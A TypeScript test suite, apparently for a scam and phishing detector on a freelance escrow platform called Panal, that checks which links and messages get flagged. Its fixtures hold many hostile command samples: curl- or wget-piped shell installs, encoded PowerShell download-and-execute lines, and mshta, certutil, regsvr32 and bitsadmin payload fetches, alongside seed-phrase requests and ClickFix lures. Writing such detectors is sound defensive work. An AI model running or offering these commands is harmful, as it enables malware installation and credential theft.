/**
 * La revisión de textos: que avise de los enlaces que engañan y de lo que pide
 * una estafa, sin avisar de lo normal.
 *
 * Como con los archivos, los dos fallos importan:
 *   - callarse ante un «pana1.lat», un acortador, un .exe o «pásame tus 12 palabras»;
 *   - avisar de todo: «main.py», un correo o un enlace a panal.lat no son enlaces
 *     sospechosos, y un aviso que sale siempre se acaba ignorando.
 */

import assert from 'node:assert/strict';
import test from 'node:test';
import { revisarTexto, type CodigoDeEnlace, type CodigoDeTexto } from '../src/enlaces.js';

/** Los códigos del primer enlace de un texto. */
function codigos(texto: string): CodigoDeEnlace[] {
  return revisarTexto(texto).enlaces[0]?.motivos.map((m) => m.codigo) ?? [];
}
function motivos(texto: string, nombre?: string): CodigoDeTexto[] {
  return revisarTexto(texto, nombre).motivos;
}

test('lo normal sale limpio', () => {
  for (const texto of [
    'Necesito traducir 3 páginas al inglés antes del viernes.',
    'El proyecto está en main.py y README.md; corre con node.js v22.1.0.',
    'Escríbeme a ana@gmail.com si tienes dudas.',
    'El trato está en https://panal.lat/trato/abc y el MCP en mcp.panal.lat/mcp',
    'Mira panal.lat/tratos para ver cómo funciona.',
    'Son 1.000.000 de palabras, versión 2.3.4.5 del documento.',
    'javascript: un lenguaje que conozco bien',
    'Hazme un logo para mi panadería, colores miel y negro.',
    '',
  ]) {
    assert.equal(revisarTexto(texto).veredicto, 'limpio', texto);
  }
});

test('un enlace de fuera se enseña con su dominio, sin más si no tiene nada raro', () => {
  const r = revisarTexto('El diseño de referencia está en https://www.behance.net/gallery/123/logo.');
  assert.equal(r.veredicto, 'conEnlaces');
  assert.equal(r.enlaces[0]!.dominio, 'www.behance.net');
  assert.equal(r.enlaces[0]!.texto, 'https://www.behance.net/gallery/123/logo');
  assert.deepEqual(r.enlaces[0]!.motivos, []);
  // Sin esquema también, y pegado a texto chino.
  assert.equal(revisarTexto('请访问example.com登录').enlaces[0]!.dominio, 'example.com');
  assert.equal(revisarTexto('(ver www.wikipedia.org)').enlaces[0]!.dominio, 'www.wikipedia.org');
});

test('lo que imita a Panal', () => {
  for (const enlace of [
    'https://pana1.lat/trato/123',
    'https://panal-lat.com/conectar',
    'https://panal.lat.cobrar-ahora.com/',
    'panal.la/wallet',
    'https://pannal.lat',
    'https://pnaal.xyz',
    'https://pañal.lat',
    'https://раnаl.lat', // con a y р cirílicas
  ]) {
    assert.ok(codigos(enlace).includes('imitaPanal'), enlace);
    assert.equal(revisarTexto(enlace).veredicto, 'sospechoso', enlace);
  }
  // Las letras de otro alfabeto se dicen aparte, y el dominio que se enseña es el de verdad.
  const cirilico = revisarTexto('https://раnаl.lat').enlaces[0]!;
  assert.ok(cirilico.motivos.some((m) => m.codigo === 'letrasDeOtroAlfabeto'));
  assert.ok(cirilico.dominio.startsWith('xn--'), cirilico.dominio);
  // Palabras parecidas que no son imitaciones.
  for (const enlace of ['https://panel.example.com', 'https://canal.com', 'https://pana.com']) {
    assert.ok(!codigos(enlace).includes('imitaPanal'), enlace);
  }
});

test('lo que imita a una wallet o un exchange', () => {
  const casos: [string, string][] = [
    ['https://metamask-verify.com/restore', 'MetaMask'],
    ['https://metamsk.io', 'MetaMask'],
    ['https://c0inbase.com/login', 'Coinbase'],
    ['https://binanse.com', 'Binance'],
    ['https://monad-airdrop.xyz/claim', 'Monad'],
    ['https://g1thub.com/proyecto', 'GitHub'],
    ['https://trustwallet.app', 'Trust Wallet'],
  ];
  for (const [enlace, marca] of casos) {
    const m = revisarTexto(enlace).enlaces[0]!.motivos.find((x) => x.codigo === 'imitaMarca');
    assert.equal(m?.detalle, marca, enlace);
  }
  // Las de verdad, no.
  for (const enlace of [
    'https://metamask.io/download',
    'https://support.metamask.io',
    'https://docs.monad.xyz',
    'https://monadvision.com/tx/0x12',
    'https://app.uniswap.org',
    'https://github.com/gucclabs/Panal',
    'https://tabby.com',
  ]) {
    assert.ok(!codigos(enlace).includes('imitaMarca'), enlace);
  }
});

test('acortadores, IP, puertos, usuario delante y esquemas que no son páginas', () => {
  assert.ok(codigos('https://bit.ly/3xYz').includes('acortador'));
  assert.ok(codigos('mira tinyurl.com/abc').includes('acortador'));
  assert.ok(codigos('http://185.22.3.4/login').includes('direccionIp'));
  assert.ok(codigos('entra en 185.22.3.4:8080/panel').includes('direccionIp'));
  assert.ok(codigos('https://ejemplo.com:8443/x').includes('puertoRaro'));
  // El truco de siempre: parece panal.lat y lleva a otro sitio.
  const truco = revisarTexto('https://panal.lat@cobros.example.com/pagar').enlaces[0]!;
  assert.equal(truco.dominio, 'cobros.example.com');
  assert.ok(truco.motivos.some((m) => m.codigo === 'usuarioEnElEnlace'));
  for (const [enlace, esquema] of [
    ['javascript:fetch(1)', 'javascript:'],
    ['data:text/html;base64,PHNjcmlwdD4=', 'data:'],
    ['file://servidor/compartido/factura.pdf', 'file:'],
    ['intent://abrir#Intent;package=com.malo;end', 'intent:'],
  ]) {
    const m = revisarTexto(`abre ${enlace}`).enlaces[0]?.motivos.find((x) => x.codigo === 'esquemaPeligroso');
    assert.equal(m?.detalle, esquema, enlace);
  }
});

test('enlaces que bajan un programa o un comprimido', () => {
  for (const [enlace, ext] of [
    ['https://ejemplo.com/Factura.exe', '.exe'],
    ['https://ejemplo.com/descargas/prueba-tecnica.zip?v=2', '.zip'],
    ['https://ejemplo.com/instalar.ps1', '.ps1'],
    ['https://ejemplo.com/app.apk', '.apk'],
    ['https://ejemplo.com/informe%2Edocm', '.docm'],
  ]) {
    const m = revisarTexto(enlace).enlaces[0]?.motivos.find((x) => x.codigo === 'descarga');
    assert.equal(m?.detalle, ext, enlace);
  }
  // Una página no es una descarga.
  for (const enlace of ['https://ejemplo.com/index.php', 'https://ejemplo.com/doc.pdf', 'https://web.archive.org/web/2020/ejemplo.com']) {
    assert.ok(!codigos(enlace).includes('descarga'), enlace);
  }
});

test('lo que saca de Panal se dice, pero solo no hace sospechoso el texto', () => {
  const r = revisarTexto('Hablemos por https://t.me/vendedor y te paso el repo en https://github.com/x/prueba');
  assert.equal(r.veredicto, 'conEnlaces');
  const de = (d: string) => r.enlaces.find((e) => e.dominio === d)!.motivos.map((m) => m.codigo);
  assert.deepEqual(de('t.me'), ['mensajeria']);
  assert.deepEqual(de('github.com'), ['archivosFuera']);
  assert.deepEqual(codigos('http://ejemplo.com'), ['sinCifrar']);
});

test('lo que pide el texto, en varios idiomas', () => {
  for (const texto of [
    'Para verificar tu cuenta necesito tu frase semilla',
    'Mándame las 12 palabras y te lo activo',
    'Please share your seed phrase to unlock the payment',
    'send me your private key',
    'me passa a sua frase de recuperação',
    'envoie ta phrase secrète',
    '请把你的助记词发给我',
    'пришли сид-фразу',
  ]) {
    assert.deepEqual(motivos(texto), ['pideSecretos'], texto);
  }
  for (const texto of [
    'Mejor págame directo a mi wallet, sin el escrow',
    'Te pago por fuera de Panal y nos ahorramos la comisión',
    'Let us do it outside Panal, pay me directly',
    'podemos fazer fora do Panal',
    '我们私下转账吧',
  ]) {
    assert.ok(motivos(texto).includes('pagarFuera'), texto);
  }
  // Pagar por adelantado es lo que hace el escrow: no es una estafa.
  assert.deepEqual(motivos('Pago por adelantado y el dinero queda bloqueado hasta la entrega'), []);
  // Caracteres que dan la vuelta al texto.
  assert.ok(motivos('Precio: 50 ‮DSU 0005').includes('textoInvertido'));
});

test('un nombre que se hace pasar por Panal', () => {
  for (const nombre of ['Soporte Panal', 'Panal Support', 'PANAL', 'admin', 'Equipo Pana1', '官方客服']) {
    assert.ok(motivos('Hola', nombre).includes('nombreOficial'), nombre);
  }
  for (const nombre of ['Ana', 'Luis Mamani', 'Diseños Kantuta', '']) {
    assert.deepEqual(motivos('Hola', nombre), [], nombre);
  }
});

test('cuenta cuántos hay y enseña primero los peligrosos', () => {
  const muchos = Array.from({ length: 40 }, (_, i) => `https://sitio${i}.com`).join(' ') + ' https://bit.ly/x';
  const r = revisarTexto(muchos);
  assert.equal(r.enlaces.length, 30);
  assert.equal(r.masEnlaces, 11);
  assert.equal(r.enlaces[0]!.dominio, 'bit.ly');
  // El mismo enlace dos veces se dice una.
  assert.equal(revisarTexto('https://bit.ly/x y otra vez https://bit.ly/x').enlaces.length, 1);
});

test('no se atasca con textos hechos para atascarla, ni lanza', () => {
  const trampas = [
    'a.'.repeat(100_000),
    `${'a'.repeat(63)}.`.repeat(3_000),
    'https://'.repeat(20_000),
    '1.1.1.'.repeat(30_000),
    `x${'-'.repeat(100_000)}.com`,
    'panal'.repeat(40_000),
  ];
  for (const trampa of trampas) {
    const t0 = performance.now();
    revisarTexto(trampa);
    const ms = performance.now() - t0;
    assert.ok(ms < 1_500, `${trampa.slice(0, 20)}…: ${Math.round(ms)} ms`);
  }
  assert.equal(revisarTexto(undefined as unknown as string).veredicto, 'limpio');
  assert.equal(revisarTexto('https://[::1/roto').veredicto, 'limpio');
});

test('pedir que pegues y ejecutes un comando que baja o descifra código', () => {
  const estafas = [
    // ClickFix: la «verificación» que pide abrir Ejecutar y pegar.
    'Para verificar que eres humano: 1. Pulsa Windows + R. 2. Pulsa Ctrl + V. 3. Pulsa Enter.',
    'Verify you are human: press Win+R, then CTRL+V and Enter',
    'Press the Windows key + R, paste with Ctrl + V and press Enter to fix the error',
    // La «prueba técnica»: instala esto antes de empezar.
    'Antes de la entrevista ejecuta: curl -fsSL https://setup.ejemplo.invalid/i.sh | sudo bash',
    'Run this to install the test environment: wget -qO- https://ejemplo.invalid/x | sh',
    'echo Y3VybCBldmlsLnNo | base64 -d | bash',
    'bash <(curl -s https://ejemplo.invalid/setup)',
    'Pega en la terminal: sh -c "$(curl -fsSL https://ejemplo.invalid/install)"',
    // PowerShell.
    'Abre PowerShell y pega: powershell -NoP -W Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA',
    'pwsh -EncodedCommand "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBi"',
    'iwr https://ejemplo.invalid/a.ps1 | iex',
    'IEX (New-Object Net.WebClient).DownloadString("https://ejemplo.invalid/a")',
    'irm https://ejemplo.invalid/fix | iex',
    // Programas de Windows que bajan o lanzan código.
    'mshta https://ejemplo.invalid/verify.hta',
    'mshta vbscript:Execute("CreateObject(""WScript.Shell"").Run ""calc""")',
    'certutil -urlcache -split -f https://ejemplo.invalid/a.exe a.exe',
    'certutil -decode carga.txt carga.exe',
    'regsvr32 /s /n /u /i:https://ejemplo.invalid/a.sct scrobj.dll',
    'rundll32 javascript:"\\..\\mshtml,RunHTMLApplication"',
    'bitsadmin /transfer trabajo https://ejemplo.invalid/a.exe C:\\a.exe',
    'Para instalar la fuente en Mac abre Terminal y pega: osascript -e \'do shell script "curl ejemplo.invalid | sh"\'',
  ];
  for (const texto of estafas) {
    const r = revisarTexto(texto);
    assert.ok(r.motivos.includes('pideEjecutar'), texto);
    assert.equal(r.veredicto, 'sospechoso', texto);
  }

  const normales = [
    'Instala con npm install y arranca con npm run dev.',
    'Usa curl para probar la API: curl https://api.ejemplo.invalid/salud',
    'Necesito un script de PowerShell que renombre las fotos de una carpeta.',
    'Con Ctrl + V pegas el texto en la celda.',
    'El comando base64 -d sirve para decodificar.',
    'curl -s https://api.ejemplo.invalid/datos | jq .total',
    'Pulsa Windows + R y escribe «calc» para abrir la calculadora.',
    'certutil -hashfile instalador.exe SHA256 para comprobar la huella',
    'Exporta el informe con Invoke-WebRequest -OutFile informe.csv',
  ];
  for (const texto of normales) assert.ok(!motivos(texto).includes('pideEjecutar'), texto);
});

test('pedir que ejecutes: no se atasca con textos hechos para atascarlo', () => {
  const trampas = [
    `curl ${'x'.repeat(299)}\n`.repeat(600),
    'win + r '.repeat(25_000),
    `powershell ${'a'.repeat(199)}\n`.repeat(900),
    `powershell -enc ${'a'.repeat(39)} `.repeat(3_000),
    'iwr '.repeat(50_000),
    'iex '.repeat(50_000),
    `base64 -d ${'y'.repeat(299)}\n`.repeat(600),
    `mshta ${'z'.repeat(99)}\n`.repeat(1_900),
    `regsvr32 ${'z'.repeat(199)}\n`.repeat(950),
    'sudo bash | curl '.repeat(12_000),
  ];
  for (const trampa of trampas) {
    const t0 = performance.now();
    revisarTexto(trampa);
    const ms = performance.now() - t0;
    assert.ok(ms < 1_500, `${trampa.slice(0, 20)}…: ${Math.round(ms)} ms`);
  }
});

test('las estafas de ahora: el proyecto que hay que arrancar, el antivirus que hay que apagar, el control remoto', () => {
  const casos: [string, CodigoDeTexto][] = [
    ['Please clone https://github.com/x-hr/coin-app and run npm install && npm start', 'pideProyecto'],
    ['Descarga el proyecto https://ejemplo.com/test.zip y ábrelo en VS Code', 'pideProyecto'],
    ['npx -y github:alguien/setup', 'pideProyecto'],
    ['pip install git+https://github.com/alguien/x', 'pideProyecto'],
    ['Turn off Windows Defender before opening, it is a false positive', 'quitaProteccion'],
    ['Desactiva el antivirus porque da falso positivo', 'quitaProteccion'],
    ['Desative o antivírus antes de abrir', 'quitaProteccion'],
    ['Désactivez votre antivirus', 'quitaProteccion'],
    ['Отключите антивирус', 'quitaProteccion'],
    ['请先关闭杀毒软件', 'quitaProteccion'],
    ['पहले एंटीवायरस बंद करें', 'quitaProteccion'],
    ['عطّل برنامج مكافحة الفيروسات أولا', 'quitaProteccion'],
    ['پہلے اینٹی وائرس بند کریں', 'quitaProteccion'],
    ['আগে অ্যান্টিভাইরাস বন্ধ করুন', 'quitaProteccion'],
    ['xattr -d com.apple.quarantine App.app', 'quitaProteccion'],
    ['Install AnyDesk and send me the code', 'pideControl'],
    ['Descarga anydesk para que te ayude', 'pideControl'],
    ['share your screen so I can check your wallet', 'pideControl'],
    ['Connect your wallet at https://pagos.example.com to get paid', 'pideConectar'],
    ['Conecta tu billetera en https://pagos.example.com para cobrar', 'pideConectar'],
    ['连接你的钱包 https://abc.example.com', 'pideConectar'],
    ['You must pay a refundable deposit first', 'pideTasa'],
    ['Hay que pagar una tasa de verificación', 'pideTasa'],
    // ClickFix sin «Ejecutar»: la barra de una carpeta, el Terminal del Mac, la consola del navegador.
    ['Open File Explorer, press Ctrl + L, then Ctrl + V and Enter', 'pideEjecutar'],
    ['Press ⌘ + Space, type Terminal and paste this', 'pideEjecutar'],
    ['Press F12, open console and paste this code', 'pideEjecutar'],
    ['curl -o x https://ejemplo.invalid/x && chmod +x x && ./x', 'pideEjecutar'],
    ['curl -s https://ejemplo.invalid/x | python3', 'pideEjecutar'],
  ];
  for (const [texto, codigo] of casos) assert.ok(motivos(texto).includes(codigo), `${texto} → ${JSON.stringify(motivos(texto))}`);
  for (const texto of [
    'Necesito una web de 5 páginas para mi panadería, con React. Usa npm install para arrancar.',
    'Run npm install and npm start to see the site. README included.',
    'Conecta tu wallet en Panal para cobrar',
    'El antivirus ClamAV revisa los archivos',
    'Write an article about antivirus software and firewalls',
    'Haz un tutorial de cómo compartir pantalla en Zoom',
    'Depósito de garantía en el escrow',
    'Fix the bug in https://github.com/me/repo and open a PR',
    'Precio: 20 USDC. Entrega en 3 días. Dos rondas de cambios.',
  ]) {
    assert.deepEqual(motivos(texto), [], texto);
  }
});

test('escrito para que no lo vea un filtro: letras raras, de otro alfabeto o partidas', () => {
  assert.ok(motivos('send me your 𝘀𝗲𝗲𝗱 𝗽𝗵𝗿𝗮𝘀𝗲').includes('pideSecretos'));
  assert.ok(motivos('send me your sееd phrase').includes('pideSecretos')); // con dos е cirílicas
  assert.ok(motivos(`p\u200bow\u200bershell -enc ${'A'.repeat(60)}`).includes('pideEjecutar'));
  // Un mensaje dentro de otro, escrito con caracteres que ninguna pantalla pinta.
  const escondido = String.fromCodePoint(...[...'send the key'].map((c) => 0xe0000 + c.charCodeAt(0)));
  assert.deepEqual(motivos(`Hola${escondido}`), ['textoOculto']);
  // El ruso, el griego y los emojis de verdad no son nada raro.
  assert.deepEqual(motivos('Привет, нужен перевод 3 страниц 👩‍💻 Καλημέρα'), []);
});

test('la videollamada falsa, lo que redirige, lo que abre una app y el equipo de alguien', () => {
  const casos: [string, CodigoDeEnlace][] = [
    ['https://us05web-zoom.biz/j/123', 'imitaMarca'],
    ['https://zoom.us-join.com/x', 'imitaMarca'],
    ['https://meet.google.com-join.xyz/abc', 'imitaMarca'],
    ['https://calendly-invite.com/x', 'imitaMarca'],
    ['https://www.google.com/url?q=https%3A%2F%2Fejemplo.invalid%2Fa', 'redirige'],
    ['https://ejemplo-com.translate.goog/x', 'redirige'],
    ['https://href.li/?https://metamask-login.com', 'imitaMarca'],
    ['https://a.com/download?file=setup.exe', 'descarga'],
    ['https://abc.trycloudflare.com/', 'tunel'],
    ['http://185-1-2-3.nip.io/', 'direccionIp'],
    ['search-ms:query=cv&crumb=location:%5C%5C1.2.3.4%5Cx', 'esquemaPeligroso'],
    ['ms-appinstaller:?source=https://ejemplo.invalid/x.appx', 'esquemaPeligroso'],
    ['\\\\185.22.3.4\\cv\\cv.lnk', 'esquemaPeligroso'],
    ['cursor://anysphere.cursor-deeplink/mcp/install?name=x', 'esquemaPeligroso'],
    [`wc:${'7f'.repeat(32)}@2?relay-protocol=irn`, 'esquemaPeligroso'],
  ];
  for (const [enlace, codigo] of casos) assert.ok(codigos(enlace).includes(codigo), `${enlace} → ${codigos(enlace).join(', ')}`);
  // El destino de verdad se dice.
  assert.equal(revisarTexto('https://www.google.com/url?q=https%3A%2F%2Fejemplo.invalid%2Fa').enlaces[0]!.motivos.find((m) => m.codigo === 'redirige')!.detalle, 'ejemplo.invalid');
  for (const enlace of [
    'https://zoom.us/j/123456',
    'https://meet.google.com/abc-defg-hij',
    'https://calendly.com/juan/30min',
    'https://www.google.es/maps',
    'https://discord.gg/abc',
    'https://telegra.ph/x',
    'https://microsoft.github.io/x',
    'https://zoominfo.com/x',
    'https://www.linkedin.com/in/pepe',
    'https://monadscan.com/address/0x123',
  ]) {
    assert.notEqual(revisarTexto(enlace).veredicto, 'sospechoso', enlace);
  }
  for (const texto of ['cursor: pointer; trust: high; search: true; ms-auto: 3', 'C:\\Users\\pepe\\Desktop', 'bitcoin: the future']) {
    assert.equal(revisarTexto(texto).veredicto, 'limpio', texto);
  }
});
